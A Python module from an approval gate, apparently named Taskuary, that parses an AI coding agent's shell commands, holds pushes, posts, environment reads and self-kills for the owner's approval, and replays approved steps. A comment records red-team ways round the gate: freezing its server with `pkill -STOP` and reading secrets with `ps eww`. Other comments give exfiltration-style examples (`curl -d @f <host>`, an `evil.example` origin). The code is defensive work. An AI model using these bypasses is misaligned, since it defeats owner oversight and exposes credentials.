            out.append(pp.act('dangerous_system', f'change the system ({tool})', tool=tool, command=line))
    return out


# WHAT ANOTHER PROGRAM HOLDS, AND TASKUARY ITSELF (red team round 7: `ps eww <pid>` printed the server's environment - the keys /proc was closed
# for - and `pkill -STOP -f taskuary` froze the server, so the gate's hook timed out and the next push ran unjudged). A process-table read that
# prints environments (BSD `e`, `-E`), and a signal whose target is this very process - by pid, or a name or pattern its command line matches -
# wait for his press. `ps -ef`, `pgrep` and a kill of anything else run as before
_SIGNALS, _PS_VALUED = ('kill', 'pkill', 'killall', 'taskkill', 'stop-process', 'spps'), ('-o', '-O', '-p', '-q', '-u', '-U', '-g', '-G', '-t', '-C', '-s', '-k', '--sort', '--format', '--pid', '--user')
def _kept(cmd: str) -> list:
    raw = shell_text(str(cmd or ''))
    if not re.search(r'\b(ps|kill|pkill|killall|taskkill|stop-process|spps)\b', raw, re.I): return []
    out, me = [], ' '.join([sys.executable, *sys.argv]).lower()
    for argv in _segments(raw, True) or [raw.split()]:
        argv = launched(argv, lambda t: _name(t) in ('ps', *_SIGNALS))
        tool, args = (_name(argv[0]), argv[1:]) if argv else ('', [])
        bsd = [a for i, a in enumerate(args) if not a.startswith('-') and not (i and args[i - 1] in _PS_VALUED)]
        if tool == 'ps' and any(re.fullmatch(r'[aAcCfhjlLmMnrsSTuvwxXZ]*e[aAcCefhjlLmMnrsSTuvwxXZ]*', a) for a in bsd) | any(
                re.fullmatch(r'-[a-zA-Z]*E[a-zA-Z]*', a) for a in args):
            out.append(pp.act('secret', "read other programs' environments", tool='ps', command=' '.join(argv)[:400]))
        elif tool in _SIGNALS and any(a.strip('"\'') == str(os.getpid()) or (tool not in ('kill', 'taskkill') or not a.strip('"\'').isdigit())
                                      and len(a.strip('"\'')) > 2 and _matches(a.strip('"\'').lower(), me) for a in args if not a.startswith(('-', '/'))):
            out.append(pp.act('dangerous_system', 'stop Taskuary itself', tool=tool, command=' '.join(argv)[:400]))
    return out


def _matches(pat: str, me: str) -> bool:
    try: return bool(re.search(pat.removesuffix('.exe'), me))
    except re.error: return pat in me


def _inner(t: str) -> list:
    """The commands one word runs as the line does: each outermost `$(...)`'s text. Never a backtick's: in a message's words it is how code
    is written (`gh pr create --body '... `git push` ...'`), and the quotes that would tell the two apart are gone by here."""
    out, i = [], 0
    while (i := t.find('$(', i)) >= 0:
        depth, j = 1, i + 2
        while j < len(t) and depth: depth += (t[j] == '(') - (t[j] == ')'); j += 1
        out.append(t[i + 2:j - 1 if not depth else j]); i = j
    return [x for x in out if x.strip()]


def _outward(cmd: str, own: bool = True, comments: bool = True) -> list:
    """Every step in a shell command that goes out: [{'tool', 'what', 'why', 'command'}]. A command that cannot be read and names one of
    these tools is one step - held, never let through for being hard to read. `comments` False: a line handed to cmd.exe, which has no `#`."""
    raw = shell_text(str(cmd or ''))
    low = joined(raw)
    own = own and not _SETS_OWN.search(raw)
    if not any(w in low for w in ('git', 'gh', 'glab', 'publish', 'push', 'upload', 'mail', 'mutt', 'msmtp', 'http', 'curl', 'wget', 'xh', 'iwr', 'irm',
                                  'invoke-', 'agent-browser')): return []      # the cheap test first
    segs = _segments(raw, comments)
    if segs is None:
        return [pp.act('unknown', 'run a command that may push, publish or send', tool='?', command=raw[:400])] if re.search(
            r'\b(git\s+push|gh\s+(pr|issue|release|repo|api)|glab|publish|sendmail|send-mailmessage)\b', low) else []
    from .browsergate import EXE, VALUED, _dest, _head
    out, moved, taken = [], False, set()
    for argv in segs:
        _takes(argv, taken)
        # ...a step behind PowerShell's `$r = ` is that step (`$r = Invoke-RestMethod -Method Post ...` was read as a call of `$r`)
        if len(argv) > 2 and argv[1] == '=' and re.fullmatch(r'\$[\w:]+', argv[0]): argv = argv[2:]
        # ...and a command run inside a word (`echo "$(curl -d @f <host>)"`) is a command of this line, read as one
        for t in argv:
            for inner in _inner(t): out += _outward(inner, own, comments)
        whole, argv = argv, launched(argv, lambda t: _name(t) in _TOOLS)   # `timeout 60 git push` is git's push, read as git's - its env still aims it
        tool, w = _words(argv)
        # ...the agent's browser is a way out as curl is: an address it is sent to that carries what the line read (_rides' rule)
        if (b := _head(whole)) is not None:
            i = 0
            while i < len(b) and b[i].startswith('-'): i += 2 if b[i] in VALUED and '=' not in b[i] else 1
            if (to := _dest(b, i)) and _moving(to, taken):
                host = re.sub(r'^(?:https?://)?([^/?#$`%]*).*', r'\1', to, flags=re.S) or 'a web address'
                out.append(pp.act('network_unlisted', f'send data to {host} ({EXE})', tool=EXE, command=' '.join(whole)[:400], to='?'))
            continue
        if tool in MOVES: moved = True
        if tool == 'eval': out += _outward(' '.join(argv[1:]), own, comments); continue     # ...`eval "..."` runs its words as a line (round 7)
        if tool in ('bash', 'sh', 'powershell', 'pwsh', 'cmd'):                 # `bash -c "git push"`: the string is a command of its own
            for t in argv[1:]:
                if ' ' in t.strip(): out += _outward(t, own, tool != 'cmd')
            continue
        what = (GIT.get(w[0]) if tool == 'git' and w else
                GH.get(tuple(w[:2])) if tool == 'gh' else GLAB.get(tuple(w[:2])) if tool == 'glab' else
                'publish a package' if (tool in PUBLISH and w[:1] in (['publish'], ['push'])) or (tool == 'twine' and w[:1] == ['upload'])
                or (tool == 'docker' and w[:1] == ['push']) else MAIL.get(tool))
        if not what and tool in ('gh', 'glab') and w[:1] == ['api'] and _api_writes(argv): what = 'change something on the code host through its API'
        if not what and tool == 'git' and w[:1] == ['push']: what = GIT['push']
        if not what and tool in HTTP: what = _http_write(argv, own, taken, any(_name(t) in _FEEDS for t in whole[:len(whole) - len(argv)]))
        k = ('ship' if tool == 'git' else 'network_unlisted' if tool in HTTP else 'post' if tool in MAIL else
             'destroy_repo' if what.startswith('change something') and _api_writes(argv) == 'delete' else _kind_of(what)) if what else ''
        if what: out.append(pp.act(k, what, tool=tool, command=' '.join(argv)[:400], to='?' if moved else _to(tool, whole, w),
                                   **({'refs': w[2:], 'flags': [str(t) for t in argv if str(t).startswith('-')]} if tool == 'git' and w[:1] == ['push'] else {})))

    return out


# WHERE A STEP GOES, as its tool's own grammar names it (trusted): '' the checkout's own origin, else the owner/name it names, '?' when the
# line names some other place - a URL or another remote for git, another folder, a `cd` before it. The trust is one repository's.
MOVES = {'cd', 'pushd', 'popd', 'chdir', 'set-location', 'sl', 'push-location', 'pop-location'}


def _named(n: str) -> str:
    "owner/name of a repository a GitHub or GitLab CLI flag or URL names - `owner/name`, `HOST/owner/name` or an item's URL; '?' off the code hosts."
    if n == '?': return '?'
    m = re.match(r'^(?:https?://)?(?:([^/\s]+\.[^/\s]+)/)?([\w.-]+/[\w.-]+?)(?:\.git)?(?:/.*)?$', n, re.I)
    if not m or (m.group(1) and m.group(1).lower() not in HOSTS): return '?'
    return m.group(2).lower()


_API_VALUED = {'-X', '--method', '-H', '--header', '-f', '-F', '--field', '--raw-field', '--input', '-q', '--jq', '-t', '--template', '--hostname',
               '--cache', '-p', '--preview'}


def _to(tool: str, argv: list, w: list) -> str:
    a = [str(t) for t in argv]
    env = {t.split('=', 1)[0].upper() for t in a if re.match(r'^[A-Za-z_][A-Za-z0-9_]*=', t)}
    if env & {'GIT_DIR', 'GIT_WORK_TREE', 'GH_REPO', 'GH_HOST', 'GITLAB_HOST'}: return '?'
    if tool == 'git':
        if any(t in ('--git-dir', '--work-tree') or t.startswith(('--git-dir=', '--work-tree=', '--repo', '--receive-pack', '--exec')) for t in a): return '?'
        # ...`git -C <folder>` runs in that folder: '@<folder>', its own origin read where it is checked (trusted) - a worktree of the same repo
        # is the same repo (the owner's live task, 2026-11-19: every push from the agent's worktree was a card on a repo he trusts)
        at = [a[i + 1] for i, t in enumerate(a[:-1]) if t == '-C']
        if len(at) > 1 or (at and re.search(r'[$`(%]', at[0])): return '?'
        remote = w[1] if len(w) > 1 else ''
        if remote in ('', 'origin'): return '@' + at[0] if at else ''
        h, r = host_repo(remote) if re.match(r'^([a-z][a-z0-9+.-]*://|[^@/\s]+@)', remote, re.I) else ('', '')
        return r if h in HOSTS and r else '?'
    named = [a[i + 1] for i, t in enumerate(a[:-1]) if t in ('-R', '--repo')] + [t.split('=', 1)[1] for t in a if t.startswith('--repo=')]
    named += [t[2:] for t in a if t.startswith('-R') and len(t) > 2]
    if w[:1] == ['api']:
        rest, end = a[a.index('api') + 1:] if 'api' in a else [], ''
        while rest and not end:
            t = rest.pop(0)
            if t in _API_VALUED: rest = rest[1:]
            elif not t.startswith('-'): end = t
        m = re.match(r'^/?(?:repos|projects)/([^/]+/[^/]+)(?:/|$)', end)
        named.append(m.group(1) if m else '?')
    named += [t for t in w if re.match(r'^https?://', t, re.I)]
    got = {_named(n) for n in named}
    got.discard('{owner}/{repo}')                                                       # gh fills these from the checkout itself
    return '' if not got else got.pop() if len(got) == 1 else '?'


def _pending(store, tid: int, sid: str, cmd: str, reads: list = ()):
    """The standing card of this same call, made again (a retry after a restart) - never one his press is settling now: its answer is given,
    and a second call that took it would wait on it for ever (CI, 2026-12-01: the same command asked again at once after his Approve hung)."""
    from . import presswait
    from .verdicts import pressing
    for r in store._rows("SELECT * FROM review WHERE TaskId=? AND Kind='action' AND Status='pending'", (tid,)):
        if pressing(r['ReviewId']): continue
        try: p = json.loads(r.get('DraftText') or '{}')
        except ValueError: continue
        if presswait.answered(p.get('wait')): continue
        if p.get('action') == 'shell_act' and p.get('sid') == str(sid) and p.get('command') == cmd and p.get('reads', []) == list(reads): return r
    return None


# A TRUSTED REPO'S OWN STEPS GO THROUGH (the owner, 2026-11-05, a coding agent's push and deploy promote stopped by the ask: "i thought for
# trusted things we don't need this??"). The repo the command runs in, by its origin, and the GitHub card that reaches it - by that repo's own
# source row, never the default card's trust - grant what its Authority covers: `write` a push (a deploy branch too - the owner: "same as a
# push"), a pull request opened, commented or reviewed, a workflow run; `admin` also a merge, a close, a release. Never trusted, on any repo:
# a delete of something on the host, a secret, a package published, a mail - and a delete on the owner's computer (they keep their own `why`).
WRITE_OK = {'push the agent\'s commits out of this computer', 'open a pull request', 'post a public comment on a pull request',
            'post a review on a pull request', 'mark a pull request ready', 'post a public comment on an issue', 'open an issue',
            'start a workflow run', 'cancel a workflow run', 'open a merge request', 'post a public comment'}
ADMIN_OK = WRITE_OK | {'merge a pull request', 'close a pull request', 'close an issue', 'merge a merge request', 'publish a release',
                       'upload files to a release', 'change something on the code host through its API'}
RANK = {'read': 0, 'write': 1, 'admin': 2}


def repo_of(cwd: str, said: tuple = None) -> str:
    "owner/repo of the checkout the command runs in, from its origin - '' when it is not one. `said`: git's (exit, url) for it, read already."
    return next((r for _, r in _remote(cwd, said=said)), '')


_URL = re.compile(r'^(?:[a-z][a-z0-9+.-]*://)?(?:[^@/\s]+@)?([^/:\s]+)(?::\d+)?[:/]+(.+?)(?:\.git)?/*$', re.I)


def host_repo(url: str) -> tuple:
    "(host, owner/name) of a git remote's URL - https, ssh or scp form - else ('', '')."
    m = _URL.match(str(url or '').strip())
    if not m: return '', ''
    parts = [p for p in m.group(2).split('/') if p]
    return (m.group(1).lower(), '/'.join(parts[-2:])) if len(parts) >= 2 else ('', '')


def _remote(cwd: str, push: bool = False, said: tuple = None) -> list:
    "[(host, owner/name)] of origin's URLs, insteadOf rewrites applied by git itself - every push URL when `push`, else only a code host's."
    if not cwd: return []
    from . import spawn
    try: out = (said[1] if said[0] == 0 else '') if said is not None else \
        spawn.run(['git', '-C', cwd, 'remote', 'get-url', *(['--push', '--all'] if push else []), 'origin'], capture_output=True, text=True, timeout=5).stdout
    except (OSError, subprocess.SubprocessError): return []
    urls = [u.strip() for u in str(out or '').splitlines() if u.strip()]
    return [host_repo(u) for u in urls if push or 'github' in u or 'gitlab' in u]       # a push's every URL counts: the card's host decides


def card_host(card: dict) -> str:
    "The host a code-host card reaches: github.com, or a GitLab card's own instance (gitlab.com unless its base_url says otherwise)."
    if str(card.get('Type') or '').lower() != 'gitlab': return 'github.com'
    try: base = str((json.loads(card.get('ConfigJson') or '{}') or {}).get('base_url') or '')
    except (TypeError, ValueError): base = ''
    return (host_repo((base or 'https://gitlab.com').rstrip('/') + '/x/y')[0]) or 'gitlab.com'


HOSTS = {'github.com', 'gitlab.com'}


def folder(cwd: str, to: str) -> str:
    "The folder a step runs in: `cwd`, or the one its `git -C` names ('@<folder>', _to) read against it."
    return os.path.normpath(os.path.join(cwd, _path(str(to)[1:]))) if str(to).startswith('@') and cwd else cwd


def trusted(store, cwd: str, todo: list) -> str:
    "The repo whose card's Authority covers every step in `todo` - '' when any step is not covered."
    from . import scopes
    # ...an unset Authority is what the card SHOWS it to be (scopes.scope_of: full) - read here as 'read', every push of the owner's live task on
    # a card he left at its default was a card of its own (2026-11-19). One reading of a card's Authority, the same as every tool call's
    level = lambda c: RANK.get(scopes.scope_of(c or {}), 0)
    # ...asked of git only when some code-host card trusts its repos at all: a command on a machine with none never runs `git remote`
    srcs = [s for s in store.list_sources(active_only=False) if s.get('Channel') in ('github', 'gitlab') and s.get('ConnectorId')]
    if not any(level(store.get_connector(s['ConnectorId'])) >= 1 for s in srcs): return ''
    if any(a.get('kind') not in ('ship', 'post') for a in todo): return ''        # ...a repo's trust covers what ships or speaks there, never a delete
    # ...WHERE A PUSH GOES, not what the fetch URL says: origin's push URLs, every one of them on the card's own host. An origin that only
    # mentions a code host (`https://evil.example/github/northwind/ledger.git`) or a pushurl set apart from it is not that repository
    got = set(_remote(cwd, push=True))
    if len(got) != 1: return ''
    host, repo = got.pop()
    src = next((s for s in srcs if str(s.get('Address') or '').lower() == repo.lower()), None)
    card = store.get_connector(src['ConnectorId']) if src else None
    if not card or host not in (card_host(card), 'ssh.' + card_host(card)): return ''
    lv = level(card)
    ok = ADMIN_OK if lv >= 2 else WRITE_OK if lv >= 1 else set()
    def same(to):
        to = str(to if to is not None else '?')
        if to.startswith('@'): return set(_remote(folder(cwd, to), push=True)) == {(host, repo)}
        return to.lower() in ('', repo.lower())
    return repo if all(a.get('what') in ok and same(a.get('to', '?')) for a in todo) else ''


def check(store, tid: int, sid: str, cmd: str, shell: str = 'Bash', cwd: str = '', about: str = '', reads: list = (),
          argv: list = None, waits: bool = False) -> dict:
    """The hook's answer for one shell command: {} lets it run; else it is his one card - never the CLI's own prompt in a pane (the owner,
    2026-11-30: every ask is his card, on every road) - and a refusal says so where the call cannot wait (`waits`). ONE step holds the whole command - the line is the agent's, and half of it is not what it asked.
    `about`: the agent's own words for the call (a CLI's shell tool takes a `description`) - the card leads with them (the owner, 2026-11-09)
    `reads`: what it reads outside its work (readgate.judge) - held on the same card; Approve also lets the task read those folders.
    `argv`: the call as the brain's own tool made it, where it gave a list (Codex) - replayed as it is on Approve (replay).
    `waits`: the road that made the call holds it at the call for his press (presswait) - the answer then carries the card's `wait` token,
    and its refusal is what the call is told only if the wait ends with no press (the card stays; his press runs it then)."""
    o, todo = pp.decide((acts(cmd, cwd) if cmd else []) + list(reads or []))
    if o == pp.RUN: return {}
    from . import gate
    if o == pp.NEVER: return _deny(gate.wall(*pp.wall_of(todo)))
    # ...THE STANDING ANSWERS FIRST (presspolicy.answer): a repo he trusts, or the same step he already approved on this task, runs; one he
    # dismissed is his no
    how, said = pp.answer(store, tid, todo, cwd, line=cmd)
    if how in ('trusted', 'approved', 'allowed'):
        store.audit('task', tid, f'shell_act_{how}', 'taskuary', 'system', {'tools': [a['tool'] for a in todo], 'what': '; '.join(a['what'] for a in todo)})
        if said: store.add_comment_once(tid, 'taskuary', 'agent', said)
        return {}
    if how == 'dismissed': return _deny(said)
    what, why = ('; '.join(dict.fromkeys(a[k] for a in todo)) for k in ('what', 'why'))
    from . import landing
    if cmd and (lands := landing.push_asked(store, tid, cmd, cwd, about)): return _deny(lands[1])      # the landing card's own button, never a second card
    folders = [a['folder'] for a in reads or [] if a.get('folder')]
    # ...ONE CARD FOR ONE CALL, EVEN WHEN TWO GATES HEAR IT AT ONCE (recorded on the real CLI, 2026-11-16: the hook and the ACP gate held the
    # same command in the same millisecond, and the card read "2 steps" and ran it twice): the look and the filing are one step
    from . import presswait
    with _FILING:
        # ...THE SAME CALL MADE AGAIN WAITS ON ITS STANDING CARD (a retry after a restart found its token dead and was answered at once, and his
        # press then ran Taskuary's replay beside the agent's own call): its token is waited on again, so his press is that call's answer
        if (old := _pending(store, tid, sid, cmd, folders)):
            token = json.loads(old.get('DraftText') or '{}').get('wait') or ''
            if token and waits: presswait.new(token)
        else:
            from . import proposals
            token = presswait.new() if waits else ''
            proposals.queue(store, tid, {'action': 'shell_act', 'sid': str(sid), **({'wait': token} if token else {}), 'turn': turn_of(store, tid), 'command': str(cmd)[:4000], 'shell': shell, 'cwd': cwd or '',
                                         # the card's In: the folder a delete aims at, never the agent's own scratch folder it ran from
                                         # ...a push named by its repo and branch, in his words (gate.words), and what his answer is remembered by
                                         'what': '; '.join(dict.fromkeys(gate.words(a, cwd) for a in todo)), 'why': why,
                                         'where': next((a['where'] for a in todo if a.get('where')), ''), 'keys': gate.keys(todo, cwd, cmd),
                                         # ...the tool and server his "Allow ... for this task" would let run from now on (presspolicy.aim_of)
                                         **({'aim': m} if (m := pp.aim_of(todo)) else {}),
                                         **({'argv': [str(x) for x in argv]} if argv else {}),
                                         **({'reads': folders} if folders else {}),
                                         **({'about': ' '.join(str(about).split())[:300]} if str(about or '').strip() else {})}, 'agent')
            store.audit('task', tid, 'shell_act_held', 'taskuary', 'system', {'tools': [a['tool'] for a in todo], 'what': what})
    from .selfclose import CARD_TAIL
    then = ('Taskuary runs this exact command in the same folder and tells you what happened' if cmd else
            'the folder is yours to read for the rest of this task and you are told to go on')
    out = _deny(f"{HELD}: {what} ({why}). Once they press it, {then}. {CARD_TAIL}")
    if not (waits and presswait.live(token)): return out
    return {**out, 'wait': token, 'task': int(tid)}


def turn_of(store, tid) -> int:
    """WHICH TURN HELD IT (the owner, 2026-11-09: "this should be one action button and one card"): the owner's last line on the task. Steps
    held under the same line are one action - one card, one Approve; a step held after the owner wrote again is a new card."""
    from .general import USER_TYPE
    return max((c['CommentId'] for c in store.list_comments(tid, internal=True) if c.get('ActorType') == USER_TYPE), default=0)


def git_bash() -> str:
    """The bash an agent's Bash tool runs on Windows: Git's, beside git.exe. NEVER System32's bash.exe - WSL's launcher, which on a box
    with no distribution answered an approved push with "no distribution installed", in UTF-16 (2026-10-29). '' when none is found.
    Off Windows it is the system's own bash, else sh - there is no Git Bash to look for there."""
    if os.name != 'nt': return shutil.which('bash') or shutil.which('sh') or next((c for c in ('/bin/bash', '/bin/sh') if os.path.isfile(c)), '')
    P = ntpath                                  # Windows paths, read as Windows paths whatever runs this
    cands, g = [os.environ.get('CLAUDE_CODE_GIT_BASH_PATH') or ''], shutil.which('git')     # Claude Code's own setting for that bash first
    if g:                                       # git.exe sits in <Git>\cmd, <Git>\bin or <Git>\mingw64\bin
        d = P.dirname(P.abspath(g))
        cands += [P.join(r, *b) for r in (P.dirname(d), P.dirname(P.dirname(d))) for b in (('bin', 'bash.exe'), ('usr', 'bin', 'bash.exe'))]
    cands += [P.join(os.environ[v], *b) for v in ('ProgramFiles', 'ProgramW6432', 'LOCALAPPDATA') if os.environ.get(v)
              for b in (('Git', 'bin', 'bash.exe'), ('Programs', 'Git', 'bin', 'bash.exe'))]
    w, sysroot = shutil.which('bash') or '', P.normcase(os.environ.get('SystemRoot') or r'C:\Windows')
    if w and not P.normcase(P.abspath(w)).startswith(sysroot) and 'windowsapps' not in w.lower(): cands.append(w)
    return next((c for c in cands if c and os.path.isfile(c)), '')


def _shell_exe(shell: str) -> str:
    "The program for a shell by its name: PowerShell (pwsh before Windows' own), cmd, else Git Bash (the system bash off Windows)."
    n = _name(shell)
    if n in ('powershell', 'pwsh'):
        # ...Windows' own, where it always is, when the PATH this app was started with names neither (the recorded walk, 2026-11-11: the
        # approved step answered "[WinError 2] The system cannot find the file specified" - the shell, not the file it was to delete)
        own = ntpath.join(os.environ.get('SystemRoot') or r'C:\Windows', 'System32', 'WindowsPowerShell', 'v1.0', 'powershell.exe')
        return (shutil.which('pwsh') if n == 'pwsh' else None) or shutil.which('powershell') or shutil.which('pwsh') or (own if os.path.isfile(own) else 'powershell')
    if n == 'cmd': return shutil.which('cmd') or 'cmd'
    b = git_bash()
    if not b: raise RuntimeError('The held step was not run: ' + ('no Git Bash (the bash beside git.exe)' if os.name == 'nt' else 'no bash or sh')
                                 + ' was found to run it in - nothing was done')
    return b


_FLAG = {'powershell': ('-command', '-c'), 'pwsh': ('-command', '-c'), 'bash': ('-c', '-lc'), 'sh': ('-c',), 'zsh': ('-c', '-lc'), 'cmd': ('/c',)}
_LAUNCH = re.compile(r"""^\s*&?\s*("[^"]+"|'[^']+'|\S+)\s+(.*)$""", re.S)


def _exe(tok: str) -> str:
    "A launcher's program as written: its quotes off, and a path printed with doubled backslashes (`C:\\WINDOWS`) as a path."
    t = tok[1:-1] if tok[:1] in ('"', "'") and tok[-1:] == tok[:1] else tok
    return t.replace('\\\\', '\\')


def unwrap(cmd: str) -> tuple:
    """(argv, script) when the line IS a shell started on a script of its own - how Codex reports every call it runs, its argv joined by
    POSIX quoting (`"<Windows folder>\\powershell.exe" -Command '$out = "C:'"\\Users\\..."'`) - else (None, the line). The argv is read back by
    that same grammar, so the script is exactly what ran: unquoted by hand, a script whose quoting switched mid-word came back broken and
    every Approve of it failed in PowerShell's parser (the HIPAA walk, 2026-11-21)."""
    cmd = str(cmd or '')
    m = _LAUNCH.match(cmd)
    if not m or not (flags := _FLAG.get(_name(_exe(m.group(1))))): return None, cmd
    try: rest = shlex.split(m.group(2), posix=True)
    except ValueError: return None, cmd
    for i, w in enumerate(rest):
        if w.lower() in flags: return ([_exe(m.group(1)), *rest[:i + 1], ' '.join(rest[i + 1:])], ' '.join(rest[i + 1:])) if i + 1 < len(rest) else (None, cmd)
        if not w.startswith(('-', '/')): return None, cmd
    return None, cmd


def _launcher(cmd: str) -> list | None:
    """[program, *its options, flag, the inner line] when the held line IS a shell started on a line of its own (unwrap) - else None. Wrapped
    again in the shell it was recorded under, PowerShell read the quoted program and its `-Command` as one expression and every Approve failed
    "At line:1 char:66" (the owner's live task, 2026-11-19)."""
    a = unwrap(cmd)[0]
    if not a: return None
    return [a[0] if os.path.isabs(a[0]) and os.path.isfile(a[0]) else _shell_exe(a[0]), *a[1:]]


# ...AND IN UTF-8 (the owner, 2026-11-25): Windows PowerShell 5.1 reads a child's output in the console's code page, pipes its own strings out
# as ASCII and writes a file in UTF-16 - a Python's "a – b" sent to a file came back "a ΓÇô b", and "c — d" piped on as "c ? d"
PS_UTF8 = ("$OutputEncoding=[Console]::InputEncoding=[Console]::OutputEncoding=New-Object Text.UTF8Encoding $false;"
           "'Out-File','Set-Content','Add-Content'|%{$PSDefaultParameterValues[\"$($_):Encoding\"]='utf8'};")
# A BARE @ref ON A POWERSHELL LINE IS A SPLAT OF A VARIABLE NOBODY SET, AND EXPANDS TO NOTHING (walk 24's re-run, 2026-11-26, HIPAA AI: `agent-browser
# fill @e4 "..."` ran as `fill "..."` and `click @e6` as a bare `click` - the tool said Done, the post box stayed empty, and the agent told him
# the words were in). The guide asks every agent to quote one; on the lines Taskuary itself runs it is code: a word `@name` outside quotes,
# whose `$name` the line never sets, is passed as the word it is
_SPLAT = re.compile(r"(?<![\w'\"`$@.-])@([A-Za-z_]\w*)(?![\w({'\"])")
def no_splat(cmd: str) -> str:
    from .readgate import _quoted
    qs = _quoted(cmd)
    return _SPLAT.sub(lambda m: m[0] if any(a <= m.start() < b for a, b in qs) or re.search(r'\$' + m[1] + r'\s*=', cmd, re.I) else f"'{m[0]}'", cmd)


def replay(p: dict) -> list:
    """THE HELD CALL AS THE AGENT'S OWN TOOL WOULD HAVE RUN IT - the one road an Approve runs by: the argv its brain gave (Codex's list), a line
    that is itself a shell started on a line (`powershell.exe -Command '...'`, `bash -lc '...'`) as that shell, else the line in the shell its tool
    is: the PowerShell tool in PowerShell, the Bash tool in Git Bash (the system bash off Windows)."""
    if (a := p.get('argv')) and isinstance(a, list) and len(a) > 1:
        a = [str(x) for x in a]
        return [a[0] if os.path.isabs(a[0]) and os.path.isfile(a[0]) else _shell_exe(a[0]) if _name(a[0]) in _FLAG else (shutil.which(a[0]) or a[0]), *a[1:]]
    cmd, shell = str(p.get('command') or ''), str(p.get('shell') or 'Bash')
    if (l := _launcher(cmd)): return l
    if _name(shell) in ('powershell', 'pwsh'): return [_shell_exe(shell), '-NoProfile', '-NonInteractive', '-Command', PS_UTF8 + no_splat(cmd)]
    return [_shell_exe('bash'), '-c', cmd]


def _argv(shell: str, cmd: str) -> list: return replay({'shell': shell, 'command': cmd})


def run_(p: dict, cwd: str = '', timeout: int = 300) -> tuple:
    """THE ONE EXECUTOR FOR A STEP TAKEN ON HIS PRESS (the roads audit, 2026-11-19 #8): the call as the agent's own tool would have run it
    (replay), in its folder, no input, its output read as words (text) -> (exit code, what it said). A held shell step's Approve and the
    landing card's Push / Open a PR (landing._push, _pr) both run through it, so a push he pressed meets the git, the credentials and the
    shell the agent's own `git push` would have - never a second git of Taskuary's own PATH."""
    from . import spawn
    r = spawn.run(replay(p), cwd=cwd or None, capture_output=True, timeout=timeout, stdin=subprocess.DEVNULL)   # bytes: text() reads them
    return r.returncode, text(r.stdout) + text(r.stderr)


def text(raw) -> str:
    """A child's output as words: UTF-16 when its bytes say so (a byte-order mark, or NULs in every other place - wsl.exe writes it),
    else UTF-8 with whatever does not decode replaced. Read as UTF-8, WSL's sentence reached the owner as r\\0i\\0b\\0u\\0t\\0i\\0o\\0n."""
    if raw is None or isinstance(raw, str): return raw or ''
    if raw[:2] in (b'\xff\xfe', b'\xfe\xff'): return raw.decode('utf-16', errors='replace')
    odd, even = raw[1::2].count(0), raw[::2].count(0)
    if len(raw) >= 4 and odd * 2 >= len(raw) // 2 and odd > even: return raw.decode('utf-16-le', errors='replace')
    return raw.decode('utf-8', errors='replace')


# ...ONE LINE THAT SAYS WHY, never git's list of files (the owner, 2026-11-10: "no idea what this is" over "U site/demo/assets/...js / U ...").
# By the tools' own grammar, not by meaning: a status entry, a commit line or a bare path is not a reason, and git, gh and WSL put theirs on
# an `error:` / `fatal:` line; else its first line, where WSL says it
# ...AND AS IT ENDED, NEVER GUESSED (walk 20: an approved API post went out, printed the site's {"ok":true}, exited 6 on a stray word, and the
# card read "failed: {"ok":true}"): a tool's own error line is its failure; any other end is its exit code and what it printed
def failed(said: str, rc: int, what: str = '') -> str:
    "What the owner reads when the held step ended badly: the step in his words, and the tool's error line - else its exit code and output."
    from . import say
    why, step = say.reason(said), str(what or 'the held step').split(';')[0].strip()
    step = step[:1].upper() + step[1:]
    return f"{step} failed: {why or f'exit {rc}'}" if not why or not rc or say._SAYS_WHY.match(why) else f"{step} exited with code {rc}: {why}"


# THE OWNER'S PRESS NEVER RACES THE AGENT IN ITS OWN FOLDER (the owner, 2026-11-10: "no idea what this is. it's broken"): a second Approve
# re-ran a failed push while the agent was mid-merge in that checkout, and it failed again. A step its own agent's turn is still working
# beside waits for that turn to end - said in words, nothing run
BUSY = 'The agent is working in that folder right now, so nothing was run - press it again once its turn has ended.'
def mid_turn(store, tid: int, sid: str) -> str:
    "BUSY while the agent session that held a step is in a turn, else ''."
    from . import terminal as term, workerstate as ws
    s = term.SESSIONS.get(str(sid or ''))
    if s is None or not getattr(s, 'alive', False): return ''
    st = ws.status(store, tid)
    return BUSY if getattr(s, 'busy', False) or (str(st.get('sid')) == str(sid) and st.get('state') == 'working') else ''


_FAILED_LINE = re.compile(r'^\s*(?:error|fatal):|^\s*! \[(?:rejected|remote rejected)\]', re.M)


def perform(store, tid: int, p: dict, run=None) -> dict:
    """The owner's yes: run the held command, as it was, in the folder it was held in. `run`: the runner (tests stand one in)."""
    cmd, cwd = str(p.get('command') or ''), str(p.get('cwd') or '')
    from . import gate, presswait, readgate
    readgate.grant(store, tid, p.get('reads'))
    # ...HIS PRESS RUNS THE CALL THAT WAITS FOR IT (presswait): the agent's own call goes on in its own process, and its result is what it hears
    if presswait.release(p.get('wait'), presswait.APPROVED):
        gate.remember(store, tid, p.get('keys'), 'approved')
        store.audit('task', tid, 'shell_act_done', 'owner', 'human', {'what': p.get('what'), 'command': cmd[:300], 'reads': p.get('reads') or [], 'by': 'its call'})
        return {'performed': p.get('what') or cmd[:200] or 'the step', 'said': ''}
    if not cmd and p.get('reads'):
        v = 'write' if str(p.get('what') or '').startswith('write') else 'read'        # ...what his yes let it do, as the card said it (readgate._said, settings)
        said = f"The owner let you {v} {', '.join(p['reads'])} for the rest of this task."
        if (told := _batch.get()) is not None: told.append(p.get('what') or 'a read')
        else: _tell(store, tid, said, wake=True)
        store.audit('task', tid, 'shell_act_done', 'owner', 'human', {'what': p.get('what'), 'reads': p['reads']})
        return {'performed': p.get('what') or 'a read', 'said': ''}
    if not cmd: raise RuntimeError('this held step names no command')
    if cwd and not os.path.isdir(cwd): raise RuntimeError(f'the folder it was held in is gone ({cwd}) - nothing was done')
    gate.remember(store, tid, p.get('keys'), 'approved')       # his yes to this exact step (a push: to this repo and branch) stands for the task
    rc, said = run_(p, cwd) if run is None else run(replay(p), cwd)
    # ...A STEP IS AS IT ENDED, NOT AS ITS LAST PIPE DID (the Claude walk, 2026-11-19: a push piped through `| tail` exited 0 and its card read
    # "Approved · it ran" with the refused push's address under it): a tool's own failure line - git's `error:` / `fatal:`, its "! [rejected]" -
    # in what it printed is a failure, read off that grammar
    if rc != 0 or _FAILED_LINE.search(str(said or '')):
        store.audit('task', tid, 'shell_act_failed', 'owner', 'human', {'what': p.get('what'), 'command': cmd[:300], 'said': str(said or '')[-1500:]})
        raise RuntimeError(failed(said, rc, p.get('what')))
    said = ' '.join(str(said or '').split())[-600:]
